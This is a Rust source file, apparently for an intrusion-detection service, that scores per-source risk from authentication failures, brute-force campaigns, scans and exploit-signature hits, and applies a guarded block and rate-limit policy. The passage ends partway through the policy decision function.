#![forbid(unsafe_code)]

#[cfg(test)]
use sentinel_core::normalize_http as normalize;
pub use sentinel_core::SignatureCategory;
use sentinel_core::{
    canonical_ip, contains_ip, inspect_http, is_allowlisted, ActionKind, Config, Decision, Event,
    EventKind, Finding, HttpEvidence as SignatureHits, Mode, PolicyConfig, Service,
};
use std::{
    collections::{BTreeSet, HashMap, VecDeque},
    net::IpAddr,
};

/// Rules that can contribute to cumulative per-source risk. Each has its own
/// contribution window so a rule that fires on every event cannot compound.
#[derive(Clone, Copy, PartialEq, Eq)]
enum RiskRule {
    HoneypotTouch,
    AuthShort,
    SmtpAuthFail,
    CredStuffing,
    HttpScan,
    PortScan,
    Signature,
    ScannerUserAgent,
    AuthSlowBruteforce,
    AuthSuccessAfterFailures,
    PrefixBruteforce,
    DistributedBruteforce,
}

const RISK_RULES: usize = 12;
/// Each verified event reclaims at most this many expired entries per table.
const GC_BATCH_SIZE: usize = 64;

#[derive(Default)]
struct AggregateWindow {
    last_seen: u64,
    members: HashMap<IpAddr, u64>,
}

/// Reclaim expired entries through an ordered index, with fixed work per event.
fn expire_entries<K: Copy + Ord + std::hash::Hash, V>(
    index: &mut BTreeSet<(u64, K)>,
    table: &mut HashMap<K, V>,
    now_secs: u64,
    max_idle_secs: u64,
) {
    for _ in 0..GC_BATCH_SIZE {
        let Some(&(seen, key)) = index.first() else {
            break;
        };
        if now_secs.saturating_sub(seen) < max_idle_secs {
            break;
        }
        index.remove(&(seen, key));
        table.remove(&key);
    }
}

impl RiskRule {
    fn contribution_window_secs(self, policy: &PolicyConfig) -> u64 {
        match self {
            RiskRule::HoneypotTouch | RiskRule::AuthShort | RiskRule::AuthSuccessAfterFailures => {
                60
            }
            RiskRule::SmtpAuthFail | RiskRule::CredStuffing => 300,
            RiskRule::HttpScan => policy.http_scan_window_secs,
            RiskRule::PortScan => policy.port_scan_window_secs,
            RiskRule::Signature | RiskRule::ScannerUserAgent => 0,
            RiskRule::AuthSlowBruteforce => policy.auth_long_window_secs,
            RiskRule::PrefixBruteforce => 300,
            RiskRule::DistributedBruteforce => 600,
        }
    }
}

/// Per-address state is bounded independently of the number/length of attacker strings.
#[derive(Default)]
struct SourceWindow {
    last_seen: u64,
    /// Exponentially decayed cumulative risk; see `decay_risk`.
    risk: f32,
    risk_at: u64,
    /// Monotonic second each rule last contributed to `risk`. Fixed size (I3).
    last_contributed: [Option<u64>; RISK_RULES],
    auth: HashMap<Service, VecDeque<u64>>,
    /// Long-window auth tier (R6.1); each deque is capped at the threshold.
    auth_long: HashMap<Service, VecDeque<u64>>,
    users: HashMap<String, u64>,
    /// 64-bit hashes of distinct normalised error paths; never the path text.
    http_paths: HashMap<u64, u64>,
    ports: HashMap<u16, u64>,
}

impl SourceWindow {
    /// Halve `risk` once per configured half-life of silence. Time comes only
    /// from the caller's monotonic clock (I4).
    fn decay_risk(&mut self, now: u64, half_life_secs: u64) {
        let elapsed = now.saturating_sub(self.risk_at);
        if elapsed > 0 && self.risk > 0.0 {
            self.risk *= 0.5f32.powf(elapsed as f32 / half_life_secs.max(1) as f32);
        }
        self.risk_at = now;
    }

    fn decayed_risk(&self, now: u64, half_life_secs: u64) -> f32 {
        let elapsed = now.saturating_sub(self.risk_at);
        if elapsed == 0 || self.risk <= 0.0 {
            return self.risk;
        }
        self.risk * 0.5f32.powf(elapsed as f32 / half_life_secs.max(1) as f32)
    }

    fn contribute(&mut self, rule: RiskRule, weight: u32, now: u64, policy: &PolicyConfig) {
        let window = rule.contribution_window_secs(policy);
        let within = self.last_contributed[rule as usize]
            .is_some_and(|last| now.saturating_sub(last) < window);
        if !within {
            self.risk = (self.risk + weight as f32).min(policy.risk_cap as f32);
            self.last_contributed[rule as usize] = Some(now);
        }
    }
}

/// Read-only operational counters (R10). Totals only; no per-source data.
#[derive(Clone, Copy, Debug, Default)]
pub struct DetectorCounters {
    pub evictions: u64,
    pub capacity_refusals: u64,
    pub traversal_signature_hits: u64,
    pub jndi_signature_hits: u64,
    pub exploit_path_signature_hits: u64,
    pub scanner_user_agent_hits: u64,
}

/// The aggregation prefix for cross-source correlation: /24 for IPv4, /64 for
/// IPv6.
fn aggregation_prefix(ip: IpAddr) -> IpAddr {
    match ip {
        IpAddr::V4(v4) => IpAddr::V4((u32::from(v4) & 0xFFFF_FF00).into()),
        IpAddr::V6(v6) => IpAddr::V6((u128::from_be_bytes(v6.octets()) & (u128::MAX << 64)).into()),
    }
}

fn hash64(text: &str) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    text.hash(&mut hasher);
    hasher.finish()
}

pub struct Detector {
    config: Config,
    sources: HashMap<IpAddr, SourceWindow>,
    /// Recency index over `sources`, so eviction and garbage collection never
    /// scan the whole table (I8).
    by_last_seen: BTreeSet<(u64, IpAddr)>,
    /// Distinct recently-failing addresses per /24 or /64 prefix (R6.3).
    /// Outer map capped at `max_prefixes`, inner at `prefix_sources`.
    prefixes: HashMap<IpAddr, AggregateWindow>,
    prefixes_by_last_seen: BTreeSet<(u64, IpAddr)>,
    /// Distinct recently-failing prefixes per 64-bit username hash (R6.4).
    /// Outer map capped at `max_tracked_users`, inner at `spray_sources`.
    /// Only the hash is kept, never the username text.
    spray_users: HashMap<u64, AggregateWindow>,
    users_by_last_seen: BTreeSet<(u64, u64)>,
    counters: DetectorCounters,
    source_retention_secs: u64,
}

impl Detector {
    pub fn new(config: &Config) -> Self {
        Self {
            config: config.clone(),
            sources: HashMap::new(),
            by_last_seen: BTreeSet::new(),
            prefixes: HashMap::new(),
            prefixes_by_last_seen: BTreeSet::new(),
            spray_users: HashMap::new(),
            users_by_last_seen: BTreeSet::new(),
            counters: DetectorCounters::default(),
            // Preserve every configured evidence window, and capped risk until
            // it decays below one integer point. Saturation is conservative for
            // extremely long operator-configured half-lives.
            source_retention_secs: 600
                .max(config.policy.auth_long_window_secs)
                .max(config.policy.port_scan_window_secs)
                .max(config.policy.http_scan_window_secs)
                .max(config.policy.risk_half_life_secs.saturating_mul(u64::from(
                    // One extra half-life also covers f32 rounding at u32::MAX.
                    u32::BITS - config.policy.risk_cap.leading_zeros() + 1,
                ))),
        }
    }

    pub fn source_count(&self) -> usize {
        self.sources.len()
    }

    pub fn prefix_count(&self) -> usize {
        self.prefixes.len()
    }

    pub fn tracked_user_count(&self) -> usize {
        self.spray_users.len()
    }

    pub fn counters(&self) -> DetectorCounters {
        self.counters
    }

    /// Text-free counter context for asynchronous AI review. Counts are taken
    /// from the same bounded windows that produced the finding, not invented
    /// from a rule name or a model's explanation.
    pub fn evidence_summary(&self, event: &Event, now: u64) -> String {
        let Some(src) = event.src.map(canonical_ip) else {
            return "No source address was observed.".into();
        };
        let policy = &self.config.policy;
        let (threshold, short_window, _, _, _) = auth_rule(policy, event.service);
        let state = self.sources.get(&self.state_key(src));
        let short = state
            .and_then(|s| s.auth.get(&event.service))
            .map_or(0, |v| {
                v.iter()
                    .filter(|t| now.saturating_sub(**t) < short_window)
                    .count()
            });
        let long = state
            .and_then(|s| s.auth_long.get(&event.service))
            .map_or(0, |v| {
                v.iter()
                    .filter(|t| now.saturating_sub(**t) < policy.auth_long_window_secs)
                    .count()
            });
        let users = state.map_or(0, |s| {
            s.users
                .values()
                .filter(|t| now.saturating_sub(**t) < 300)
                .count()
        });
        let paths = state.map_or(0, |s| {
            s.http_paths
                .values()
                .filter(|t| now.saturating_sub(**t) < policy.http_scan_window_secs)
                .count()
        });
        let ports = state.map_or(0, |s| {
            s.ports
                .values()
                .filter(|t| now.saturating_sub(**t) < policy.port_scan_window_secs)
                .count()
        });
        let prefix = self.prefixes.get(&aggregation_prefix(src)).map_or(0, |w| {
            w.members
                .values()
                .filter(|t| now.saturating_sub(**t) < 300)
                .count()
        });
        let distributed = event
            .user
            .as_ref()
            .and_then(|u| self.spray_users.get(&hash64(u.as_str())))
            .map_or(0, |w| {
                w.members
                    .values()
                    .filter(|t| now.saturating_sub(**t) < 600)
                    .count()
            });
        let scope = if src.is_ipv6() {
            format!(
                "shared IPv6 /{} state; counts may cover multiple addresses",
                policy.ipv6_state_prefix
            )
        } else {
            "one IPv4 address".into()
        };
        format!("Trusted detector observations at this incident: source_state_available={}; counter_scope={}; when source state is unavailable, source-counter zeros mean unknown history, not proof of no activity. service={:?}; observed auth failures={} in {}s (threshold {}); long-window auth failures={} in {}s (threshold {}); distinct failing usernames={} in 300s (threshold {}); distinct normalized HTTP error paths={} in {}s (threshold {}, statuses 400/403/404/405); distinct scan ports={} in {}s (threshold {}); failing addresses in source aggregation prefix={} in 300s (threshold {}); prefixes failing the same username={} in 600s (threshold {}). Counters are capped at their retention limits, so counts at a cap are lower bounds. These are observations and configured thresholds, not a threat verdict.",state.is_some(),scope,event.service,short,short_window,threshold,long,policy.auth_long_window_secs,policy.auth_failures_long,users,policy.stuffing_users,paths,policy.http_scan_window_secs,policy.http_scan_requests,ports,policy.port_scan_window_secs,policy.port_scan_ports,prefix,policy.prefix_sources,distributed,policy.spray_sources)
    }

    /// The key that per-source state is stored under: IPv6 sources share a
    /// configurable prefix so rotation inside one subscriber prefix shares
    /// counters (R6.2). Decisions still target the event's own address.
    fn state_key(&self, ip: IpAddr) -> IpAddr {
        match ip {
            IpAddr::V6(v6) => {
                let prefix = u32::from(self.config.policy.ipv6_state_prefix.clamp(48, 128));
                let mask = u128::MAX << (128 - prefix);
                IpAddr::V6((u128::from_be_bytes(v6.octets()) & mask).into())
            }
            v4 => v4,
        }
    }

    /// Update the cross-source tables for a verified auth failure and report
    /// (prefix_bruteforce fired, distributed_bruteforce fired).
    fn distributed_auth_signals(
        &mut self,
        src: IpAddr,
        user: Option<&str>,
        now_secs: u64,
    ) -> (bool, bool) {
        let policy = &self.config.policy;
        let prefix_sources = policy.prefix_sources;
        let spray_sources = policy.spray_sources;
        let max_prefixes = policy.max_prefixes.unwrap_or(policy.max_sources);
        let max_tracked_users = policy.max_tracked_users;
        let prefix = aggregation_prefix(src);
        let mut prefix_fired = false;
        if self.prefixes.contains_key(&prefix) || self.prefixes.len() < max_prefixes {
            if let Some(previous) = self.prefixes.get(&prefix) {
                self.prefixes_by_last_seen
                    .remove(&(previous.last_seen, prefix));
            }
            let window = self.prefixes.entry(prefix).or_default();
            window.last_seen = now_secs;
            self.prefixes_by_last_seen.insert((now_secs, prefix));
            let addrs = &mut window.members;
            addrs.retain(|_, last| now_secs.saturating_sub(*last) < 300);
            if addrs.contains_key(&src) || addrs.len() < prefix_sources {
                addrs.insert(src, now_secs);
            }
            prefix_fired = addrs.len() >= prefix_sources;
        }
        let mut spray_fired = false;
        if let Some(user) = user {
            let hash = hash64(user);
            if self.spray_users.contains_key(&hash) || self.spray_users.len() < max_tracked_users {
                if let Some(previous) = self.spray_users.get(&hash) {
                    self.users_by_last_seen.remove(&(previous.last_seen, hash));
                }
                let window = self.spray_users.entry(hash).or_default();
                window.last_seen = now_secs;
                self.users_by_last_seen.insert((now_secs, hash));
                let prefixes = &mut window.members;
                prefixes.retain(|_, last| now_secs.saturating_sub(*last) < 600);
                if prefixes.contains_key(&prefix) || prefixes.len() < spray_sources {
                    prefixes.insert(prefix, now_secs);
                }
                spray_fired = prefixes.len() >= spray_sources;
            }
        }
        (prefix_fired, spray_fired)
    }

    /// Test-only: whether any retained detector string contains `needle` (I5).
    #[cfg(test)]
    fn retains_text(&self, needle: &str) -> bool {
        self.sources
            .values()
            .any(|state| state.users.keys().any(|user| user.contains(needle)))
    }

    /// Stateless exploit-signature checks: no per-source state is read or
    /// written, so they apply before the allowlist and capacity gates. The
    /// normalized path and query string are matched separately, and the query
    /// and user agent are used for matching only (I5).
    fn stateless_checks(&self, event: &Event) -> (Finding, SignatureHits) {
        let mut finding = Finding::default();
        let Some(http) = &event.http else {
            return (finding, SignatureHits::default());
        };
        // Trusted sensors classify transient request text before redaction.
        // Older journals have no evidence field and use the same shared
        // classifier on their existing metadata. JSON sensors discard claims
        // of pre-redaction evidence and cannot set verified_src.
        let hits = http
            .evidence
            .unwrap_or_else(|| inspect_http(http.path.as_str(), http.user_agent.as_str()));
        if hits.exploit() {
            add(&mut finding, "http_exploit_path", 100);
            if (200..300).contains(&http.status) {
                // Zero weight: a marker for alerting, not extra evidence.
                add(&mut finding, "exploit_success_suspected", 0);
            }
        }
        if hits.scanner {
            add(&mut finding, "scanner_user_agent", 40);
        }
        (finding, hits)
    }

    /// Among the 16 least-recently-seen sources, evict the one with the
    /// lowest decayed risk, provided that risk is below `triage_score`.
    /// Sources that already carry actionable evidence are never evicted.
    fn try_evict(&mut self, now_secs: u64) -> bool {
        let half_life = self.config.policy.risk_half_life_secs;
        let triage = self.config.policy.triage_score as f32;
        let mut candidate: Option<(u64, IpAddr, f32)> = None;
        for &(seen, ip) in self.by_last_seen.iter().take(16) {
            let Some(state) = self.sources.get(&ip) else {
                continue;
            };
            let risk = state.decayed_risk(now_secs, half_life);
            if risk < triage && candidate.is_none_or(|(_, _, best)| risk < best) {
                candidate = Some((seen, ip, risk));
            }
        }
        let Some((seen, ip, _)) = candidate else {
            return false;
        };
        self.sources.remove(&ip);
        self.by_last_seen.remove(&(seen, ip));
        self.counters.evictions += 1;
        true
    }

    /// `now_secs` must come from a monotonic clock, never the untrusted event timestamp.
    pub fn evaluate(&mut self, event: &Event, now_secs: u64) -> Finding {
        let Some(src) = event.src.map(canonical_ip) else {
            return Finding::default();
        };
        // An outbound indicator is a signal about the local host, so it is
        // reported before the allowlist: a compromised allowlisted host must
        // still produce a notification.
        if event.kind == EventKind::OutboundHit {
            return Finding {
                score: 60,
                rules: vec!["outbound_ioc".to_owned()],
                risk: 0,
            };
        }
        let (stateless, signature_hits) = self.stateless_checks(event);
        self.counters.traversal_signature_hits += u64::from(signature_hits.traversal);
        self.counters.jndi_signature_hits += u64::from(signature_hits.jndi);
        self.counters.exploit_path_signature_hits += u64::from(signature_hits.exploit_path);
        self.counters.scanner_user_agent_hits += u64::from(signature_hits.scanner);
        if self.config.is_allowlisted(src) {
            // Allowlisted sources are never blocked, but exploit signatures
            // from them still surface so a compromised host gets investigated.
            return stateless;
        }
        // Unverified observations cannot poison a victim's counters for later TCP sessions.
        if !event.verified_src {
            return Finding::default();
        }
        // Bounded reclamation also covers prefix/spray state: no event sweeps
        // the full outer maps, including the first event after a long idle.
        if self.source_retention_secs != u64::MAX {
            expire_entries(
                &mut self.by_last_seen,
                &mut self.sources,
                now_secs,
                self.source_retention_secs,
            );
        }
        expire_entries(
            &mut self.prefixes_by_last_seen,
            &mut self.prefixes,
            now_secs,
            300,
        );
        expire_entries(
            &mut self.users_by_last_seen,
            &mut self.spray_users,
            now_secs,
            600,
        );
        // Cross-source aggregation sees every verified auth failure, with or
        // without a per-source slot: distributed campaigns coincide with
        // table pressure (R6.3, R6.4). Both rules fire on the current event.
        let mut aggregate: [Option<(&'static str, u32, RiskRule)>; 2] = [None, None];
        if event.kind == EventKind::AuthFail {
            let user = event
                .user
                .as_ref()
                .map(|u| u.as_str())
                .filter(|u| !u.is_empty());
            let (prefix_fired, spray_fired) = self.distributed_auth_signals(src, user, now_secs);
            if prefix_fired {
                aggregate[0] = Some(("prefix_bruteforce", 60, RiskRule::PrefixBruteforce));
            }
            if spray_fired {
                aggregate[1] = Some((
                    "distributed_bruteforce",
                    60,
                    RiskRule::DistributedBruteforce,
                ));
            }
        }
        // Per-source state is keyed by the IPv6 state prefix; the decision
        // target remains the event's own address (R6.2).
        let key = self.state_key(src);
        if let Some(state) = self.sources.get_mut(&key) {
            // Existing entries stay fresh on any verified event.
            if state.last_seen != now_secs {
                self.by_last_seen.remove(&(state.last_seen, key));
                self.by_last_seen.insert((now_secs, key));
                state.last_seen = now_secs;
            }
        } else {
            // Allocate only for events that can contribute evidence (R3.1):
            // benign verified traffic must never fill the table.
            let qualifies = matches!(
                event.kind,
                EventKind::AuthFail | EventKind::HoneypotTouch | EventKind::Scan
            ) || event
                .http
                .as_ref()
                .is_some_and(|http| (400..500).contains(&http.status))
                || !stateless.rules.is_empty();
            if !qualifies {
                return stateless;
            }
            if self.sources.len() >= self.config.policy.max_sources && !self.try_evict(now_secs) {
                self.counters.capacity_refusals += 1;
                // Evidence must not be diluted: `detection_capacity` would
                // downgrade the decision to Notify, so it is reported only
                // when there is no signature or aggregation hit at all.
                let mut fallback = stateless;
                for (rule, weight, _) in aggregate.into_iter().flatten() {
                    add(&mut fallback, rule, weight);
                }
                if !fallback.rules.is_empty() {
                    return fallback;
                }
                return Finding {
                    score: 40,
                    rules: vec!["detection_capacity".to_owned()],
                    risk: 0,
                };
            }
            self.sources.insert(
                key,
                SourceWindow {
                    last_seen: now_secs,
                    risk_at: now_secs,
                    ..Default::default()
                },
            );
            self.by_last_seen.insert((now_secs, key));
        }
        let state = self.sources.get_mut(&key).expect("inserted above");
        // Decay first, on every event that reaches per-source state (R2.2).
        state.decay_risk(now_secs, self.config.policy.risk_half_life_secs);
        let mut finding = stateless;
        if signature_hits.exploit() {
            state.contribute(RiskRule::Signature, 100, now_secs, &self.config.policy);
        }
        if signature_hits.scanner {
            state.contribute(
                RiskRule::ScannerUserAgent,
                40,
                now_secs,
                &self.config.policy,
            );
        }
        for (rule, weight, risk_rule) in aggregate.into_iter().flatten() {
            add(&mut finding, rule, weight);
            state.contribute(risk_rule, weight, now_secs, &self.config.policy);
        }
        if event.kind == EventKind::HoneypotTouch {
            // One curious connection is evidence, not grounds to block.
            add(&mut finding, "honeypot_touch", 60);
            state.contribute(RiskRule::HoneypotTouch, 60, now_secs, &self.config.policy);
        }
        if event.kind == EventKind::AuthFail {
            let (threshold, window, weight, rule, risk_rule) =
                auth_rule(&self.config.policy, event.service);
            let failures = state.auth.entry(event.service).or_default();
            // Keep enough recent failures for the success audit even when an
            // operator configures a short brute-force threshold below it.
            let cap = threshold.max(self.config.policy.success_after_failures);
            push_window(failures, now_secs, window, cap);
            if failures.len() >= threshold {
                add(&mut finding, rule, weight);
                state.contribute(risk_rule, weight, now_secs, &self.config.policy);
            }
            // Slow brute force: a second, longer window per source and service
            // catches attackers that stay under the per-minute threshold.
            let long = state.auth_long.entry(event.service).or_default();
            push_window(
                long,
                now_secs,
                self.config.policy.auth_long_window_secs,
                self.config.policy.auth_failures_long,
            );
            if long.len() >= self.config.policy.auth_failures_long {
                add(&mut finding, "auth_slow_bruteforce", 100);
                state.contribute(
                    RiskRule::AuthSlowBruteforce,
                    100,
                    now_secs,
                    &self.config.policy,
                );
            }
            state
                .users
                .retain(|_, last| now_secs.saturating_sub(*last) < 300);
            if let Some(user) = event.user.as_ref().filter(|u| !u.as_str().is_empty()) {
                let key = user.as_str().to_owned();
                if state.users.contains_key(&key)
                    || state.users.len() < self.config.policy.stuffing_users
                {
                    state.users.insert(key, now_secs);
                }
                if state.users.len() >= self.config.policy.stuffing_users {
                    add(&mut finding, "cred_stuffing", 100);
                    state.contribute(RiskRule::CredStuffing, 100, now_secs, &self.config.policy);
                }
            }
        }
        if event.kind == EventKind::AuthOk {
            // A success from a source with recent failures still in its short
            // window suggests the brute force worked (R7.3).
            let (_, window, _, _, _) = auth_rule(&self.config.policy, event.service);
            if let Some(failures) = state.auth.get_mut(&event.service) {
                while failures
                    .front()
                    .is_some_and(|t| now_secs.saturating_sub(*t) >= window)
                {
                    failures.pop_front();
                }
                if failures.len() >= self.config.policy.success_after_failures {
                    add(&mut finding, "auth_success_after_failures", 60);
                    state.contribute(
                        RiskRule::AuthSuccessAfterFailures,
                        60,
                        now_secs,
                        &self.config.policy,
                    );
                }
            }
        }
        if let Some(http) = &event.http {
            // Distinct-path probing is the scanner signal; one client retrying
            // a single missing asset is not. 401 belongs to the auth rules and
            // 429 is the server pushing back, so neither counts (R9).
            if matches!(http.status, 400 | 403 | 404 | 405) {
                let window = self.config.policy.http_scan_window_secs;
                state
                    .http_paths
                    .retain(|_, last| now_secs.saturating_sub(*last) < window);
                let cap = self.config.policy.http_scan_requests;
                let hash = signature_hits.path_hash;
                if state.http_paths.contains_key(&hash) || state.http_paths.len() < cap {
                    state.http_paths.insert(hash, now_secs);
                }
                if state.http_paths.len() >= cap {
                    add(&mut finding, "http_scan", 80);
                    state.contribute(RiskRule::HttpScan, 80, now_secs, &self.config.policy);
                }
            }
        }
        if matches!(event.kind, EventKind::Scan) {
            let window = self.config.policy.port_scan_window_secs;
            state
                .ports
                .retain(|_, last| now_secs.saturating_sub(*last) < window);
            if let Some(port) = event.dst_port {
                let cap = self.config.policy.port_scan_ports;
                if state.ports.contains_key(&port) || state.ports.len() < cap {
                    state.ports.insert(port, now_secs);
                }
                if state.ports.len() >= cap {
                    add(&mut finding, "port_scan", 60);
                    state.contribute(RiskRule::PortScan, 60, now_secs, &self.config.policy);
                }
            }
        }
        // A benign event from a source with residual risk must not trigger
        // action, so `risk` is surfaced only alongside at least one fired rule.
        if !finding.rules.is_empty() {
            finding.risk = state.risk.max(0.0).floor() as u32;
        }
        finding
    }
}

/// The short auth-failure rule for a service:
/// (threshold, window seconds, weight, rule name, risk rule).
fn auth_rule(policy: &PolicyConfig, service: Service) -> (usize, u64, u32, &'static str, RiskRule) {
    match service {
        Service::Smtp => (10, 300, 80, "smtp_auth_fail", RiskRule::SmtpAuthFail),
        Service::Ssh => (
            policy.auth_failures_for(service),
            60,
            100,
            "ssh_bruteforce",
            RiskRule::AuthShort,
        ),
        Service::Db => (
            policy.auth_failures_for(service),
            60,
            100,
            "db_auth_fail",
            RiskRule::AuthShort,
        ),
        Service::Synapcores => (
            policy.auth_failures_for(service),
            60,
            100,
            "aidb_auth_fail",
            RiskRule::AuthShort,
        ),
        Service::Http => (
            policy.auth_failures_for(service),
            60,
            100,
            "http_auth_fail",
            RiskRule::AuthShort,
        ),
        Service::Honeypot => (
            policy.auth_failures_for(service),
            60,
            100,
            "honeypot_auth_fail",
            RiskRule::AuthShort,
        ),
        _ => (
            policy.auth_failures_for(service),
            60,
            100,
            "auth_fail",
            RiskRule::AuthShort,
        ),
    }
}

fn push_window(timestamps: &mut VecDeque<u64>, now: u64, window: u64, cap: usize) {
    while timestamps
        .front()
        .is_some_and(|t| now.saturating_sub(*t) >= window)
    {
        timestamps.pop_front();
    }
    if timestamps.len() == cap {
        timestamps.pop_front();
    }
    timestamps.push_back(now);
}

fn add(finding: &mut Finding, rule: &str, score: u32) {
    finding.score = finding.score.saturating_add(score);
    finding.rules.push(rule.to_owned());
}

struct Offender {
    expires: u64,
    last_block: u64,
    count: u32,
    proposal_id: u64,
    failed: bool,
    prior: Option<OffenderPrior>,
    pending: bool,
}
#[derive(Clone, Copy)]
struct OffenderPrior {
    expires: u64,
    last_block: u64,
    count: u32,
    proposal_id: u64,
    failed: bool,
}

/// A second independent authorization check before anything reaches the enforcer.
pub struct Policy {
    mode: Mode,
    config: PolicyConfig,
    allowlist: Vec<ipnet::IpNet>,
    shared_sources: Vec<ipnet::IpNet>,
    offenders: HashMap<IpAddr, Offender>,
    recent_blocks: VecDeque<u64>,
    last_gc: u64,
    next_proposal_id: u64,
}

impl Policy {
    pub fn new(config: &Config) -> Self {
        Self {
            mode: config.mode,
            config: config.policy.clone(),
            allowlist: config.allowlist.clone(),
            shared_sources: config.shared_sources.clone(),
            offenders: HashMap::new(),
            recent_blocks: VecDeque::new(),
            last_gc: 0,
            next_proposal_id: 0,
        }
    }

    pub fn offender_count(&self) -> usize {
        self.offenders.len()
    }

    /// Release a failed reservation so an unavailable enforcer does not suppress future protection.
    /// The attempt still consumes circuit-breaker budget, bounding repeated backend failures.
    pub fn enforcement_failed(&mut self, ip: IpAddr, proposal_id: u64) {
        if let Some(state) = self.offenders.get_mut(&canonical_ip(ip)) {
            if state.proposal_id == proposal_id && !state.failed && state.pending {
                if let Some(prior) = state.prior.take() {
                    state.expires = prior.expires;
                    state.last_block = prior.last_block;
                    state.count = prior.count;
                    state.proposal_id = prior.proposal_id;
                    state.failed = prior.failed;
                    state.pending = false;
                } else {
                    state.expires = 0;
                    state.count = state.count.saturating_sub(1);
                    state.failed = true;
                    state.pending = false;
                }
            }
        }
    }

    pub fn enforcement_succeeded(&mut self, ip: IpAddr, proposal_id: u64) {
        if let Some(state) = self.offenders.get_mut(&canonical_ip(ip)) {
            if state.proposal_id == proposal_id {
                state.pending = false;
                state.prior = None;
            }
        }
    }

    /// Model/fleet suggestions use the same authorization and global attempt
    /// budget as deterministic rules. Only the caller's locally verified event
    /// supplies identity; no remote verdict can choose another target or unblock.
    pub fn decide_external(
        &mut self,
        event: &Event,
        ttl_secs: u32,
        now_secs: u64,
        reason: &str,
    ) -> Decision {
        let target = event.src.map(canonical_ip);
        if ttl_secs == 0 {
            return Decision {
                action: ActionKind::Refused,
                target,
                ttl_secs: 0,
                proposal_id: None,
                reason: "external recommendation has zero TTL".into(),
            };
        }
        let ttl = ttl_secs.min(self.config.max_ttl_secs);
        if target
            .and_then(|ip| self.offenders.get(&ip))
            .is_some_and(|state| state.pending && !state.failed)
        {
            return Decision {
                action: ActionKind::Ignore,
                target,
                ttl_secs: 0,
                proposal_id: None,
                reason: "enforcement for this source is awaiting acknowledgement".into(),
            };
        }
        let prior = target
            .and_then(|ip| self.offenders.get(&ip))
            .filter(|o| o.expires > now_secs)
            .map(|o| OffenderPrior {
                expires: o.expires,
                last_block: o.last_block,
                count: o.count,
                proposal_id: o.proposal_id,
                failed: o.failed,
            });
        if let Some(prior) = prior {
            if now_secs.saturating_add(ttl as u64) <= prior.expires {
                return Decision {
                    action: ActionKind::Ignore,
                    target,
                    ttl_secs: 0,
                    proposal_id: None,
                    reason: "existing block deadline retained".into(),
                };
            }
            if let Some(ip) = target {
                if let Some(state) = self.offenders.get_mut(&ip) {
                    state.expires = 0;
                }
            }
        }
        let finding = Finding {
            score: self.config.block_score,
            rules: vec!["external_verdict".into()],
            risk: 0,
        };
        let mut result = self.decide(event, &finding, now_secs);
        if matches!(result.action, ActionKind::Block | ActionKind::WouldBlock) {
            result.ttl_secs = ttl;
            result.reason = reason.chars().take(160).collect();
            if let Some(ip) = target {
                if let Some(state) = self.offenders.get_mut(&ip) {
                    state.expires = now_secs.saturating_add(ttl as u64);
                    state.prior = prior;
                    if let Some(prior) = prior {
                        state.count = prior.count;
                        state.last_block = prior.last_block;
                    }
                }
            }
        } else if let (Some(ip), Some(prior)) = (target, prior) {
            if let Some(state) = self.offenders.get_mut(&ip) {
                state.expires = prior.expires;
            }
        }
        result
    }

    pub fn decide(&mut self, event: &Event, finding: &Finding, now_secs: u64) -> Decision {
        // Slow, multi-signal campaigns act through accumulated risk; a single
        // event's score keeps its per-event meaning (R2.6).
        let effective_score = finding.score.max(finding.risk);
        let target = event.src.map(canonical_ip);
        let decision = |action, ttl_secs, reason: &str| Decision {
            action,
            target,
            ttl_secs,
            proposal_id: None,
            reason: reason.to_owned(),
        };
        if event.sensor.as_str() == "sentinel-pqc" && target.is_none() {
            return decision(
                ActionKind::Notify,
                0,
                "cryptographic posture requires operator review",
            );
        }
        let Some(ip) = target else {
            return decision(ActionKind::Ignore, 0, "no source address");
        };
        // Outbound indicators concern the local host itself, so they outrank
        // the allowlist: an allowlisted host beaconing to an IOC still notifies.
        if event.kind == EventKind::OutboundHit {
            return decision(
                ActionKind::Notify,
                0,
                "outbound indicator: investigate host; never auto-block",
            );
        }
        if is_allowlisted(ip, &self.allowlist) {
            if effective_score >= self.config.triage_score {
                return decision(
                    ActionKind::Notify,
                    0,
                    "allowlisted source: never blocked; investigate",
                );
            }
            return decision(ActionKind::Ignore, 0, "allowlisted source");
        }
        if finding
            .rules
            .iter()
            .any(|rule| rule == "detection_capacity")
        {
            return decision(ActionKind::Notify, 0, "detector capacity reached");
        }
        if effective_score < self.config.triage_score {
            return decision(ActionKind::Ignore, 0, "below action threshold");
        }
        if !event.verified_src {
            return decision(
                ActionKind::Refused,
                0,
                "source is not verified by a completed TCP session",
            );
        }
        if self.shared_sources.iter().any(|net| contains_ip(net, ip)) {
            return decision(
                ActionKind::RateLimit,
                0,
                "shared source: rate limiting recommended (advisory only); never block",
            );
        }
        if effective_score < self.config.block_score {
            return decision(
                ActionKind::RateLimit,
                0,
                "ambiguous evidence: rate limiting and triage recommended (advisory only)",
            );
        }
        if now_secs.saturating_sub(self.last_gc) >= 60 {
            self.offenders
                .retain(|_, state| now_secs.saturating_sub(state.last_block) < 86_400);
            self.last_gc = now_secs;
        }
        if let Some(state) = self.offenders.get(&ip) {
            if state.expires > now_secs {
                return decision(ActionKind::Ignore, 0, "block already active");
            }
        }
        while self
            .recent_blocks
            .front()
            .is_some_and(|time| now_secs.saturating_sub(*time) >= 60)
        {
            self.recent_blocks.pop_front();
        }
        if self.recent_blocks.len() >= self.config.max_blocks_per_minute {
            return decision(ActionKind::Refused, 0, "block-rate circuit breaker open");
        }
        if !self.offenders.contains_key(&ip) && self.offenders.len() >= self.config.max_sources {
            return decision(ActionKind::Refused, 0, "policy offender capacity reached");
        }
        let Some(proposal_id) = self.next_proposal_id.checked_add(1) else {
            return decision(ActionKind::Refused, 0, "proposal sequence exhausted");
        };
        self.next_proposal_id = proposal_id;
        let previous = self
            .offenders
            .get(&ip)
            .filter(|s| now_secs.saturating_sub(s.last_block) < 86_400)
            .map_or(0, |s| s.count);
        let ttl_secs = self
            .config
            .base_ttl_secs
            .saturating_mul(4u32.saturating_pow(previous.min(16)))
            .min(self.config.max_ttl_secs);
        self.offenders.insert(
            ip,
            Offender {
                expires: now_secs.saturating_add(ttl_secs as u64),
                last_block: now_secs,
                count: previous.saturating_add(1),
                proposal_id,
                failed: false,
                prior: None,
                pending: self.mode == Mode::Enforce,
            },
        );
        self.recent_blocks.push_back(now_secs);
        let action = if self.mode == Mode::DryRun {
            ActionKind::WouldBlock
        } else {
            ActionKind::Block
        };
